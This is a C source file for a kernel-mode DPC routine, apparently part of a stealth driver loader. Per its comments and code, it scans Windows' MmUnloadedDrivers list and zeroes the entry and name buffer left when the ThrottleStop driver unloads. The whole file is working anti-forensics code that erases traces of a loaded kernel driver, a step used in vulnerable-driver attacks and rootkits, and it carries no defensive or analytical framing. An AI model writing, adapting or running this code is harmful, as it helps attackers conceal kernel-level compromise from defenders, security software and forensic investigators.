// dpc.c - runs from the pool tail 10s after staging to clear the MmUnloadedDrivers
// entry that gets written when ThrottleStop unloads. standalone, no imports.

#include "loader_abi.h"

typedef unsigned char  u8;
typedef unsigned short u16;
typedef unsigned int   u32;
typedef unsigned long long u64;

typedef struct _DPC_CTX {
    u64 unloaded_va;
    u8 name[24];
    u64 miv; // MmIsAddressValid pointer, may be 0
} DPC_CTX;

typedef u8 (*miv_t)(u64);

static int is_kva(u64 p) { return p >= 0xFFFF800000000000ULL && p < 0xFFFFFFFFFFFF0000ULL; }

// every deref in here goes through MmIsAddressValid first; a DPC fault is a bugcheck
static int addr_ok(miv_t miv, u64 a, u32 n) {
    u64 last;
    if (!miv || !is_kva(a) || !n) return 0;
    last = a + (u64)n - 1;
    if (last < a || !is_kva(last)) return 0;
    if (!miv(a)) return 0;
    if (((a ^ last) >> 12) && !miv(last)) return 0;
    return 1;
}

__declspec(dllexport) void dpc_entry(void* dpc, void* ctx, void* a1, void* a2) {
    (void)dpc; (void)a1; (void)a2;
    DPC_CTX* c = (DPC_CTX*)ctx;
    miv_t miv;
    u64 arr_va, arr;
    u32 nchars, i;
    if (!c) return;
    miv = (miv_t)c->miv;
    arr_va = c->unloaded_va;
    if (!addr_ok(miv, arr_va, 8)) return;
    arr = *(volatile u64*)arr_va;
    if (!addr_ok(miv, arr, 50u * 0x28u)) return;

    nchars = 0;
    while (nchars < 23 && c->name[nchars]) nchars++;
    if (!nchars) return;

    for (i = 0; i < 50; i++) {
        u64 e = arr + (u64)i * 0x28;
        u16 len = *(volatile u16*)e;
        u64 buf = *(volatile u64*)(e + 8);
        u8* w;
        int match = 1;
        u32 j;
        if (!len || !buf) continue;
        if (len > 512) continue;
        if (!addr_ok(miv, buf, len)) continue;
        if (len < nchars) continue;
        w = (u8*)buf + (len - nchars);
        for (j = 0; j < nchars; j++) {
            u8 x = w[j], y = c->name[j];
            if (x >= 'A' && x <= 'Z') x += 32;
            if (y >= 'A' && y <= 'Z') y += 32;
            if (x != y) { match = 0; break; }
        }
        if (!match) continue;
        for (j = 0; j < len; j++) ((volatile u8*)buf)[j] = 0;
        for (j = 0; j < 0x28; j++) ((volatile u8*)e)[j] = 0;
    }
}
